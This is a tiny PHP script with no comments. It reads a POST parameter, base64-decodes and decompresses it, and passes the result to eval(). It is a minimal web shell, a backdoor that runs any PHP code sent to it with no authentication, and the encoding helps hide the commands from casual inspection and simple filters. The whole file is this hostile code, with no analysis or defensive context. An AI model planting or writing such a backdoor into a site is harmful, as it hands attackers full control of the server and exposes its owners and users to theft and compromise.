<?php
$packed = $_POST["z"] ?? "";
$code = gzinflate(base64_decode($packed));
eval($code);

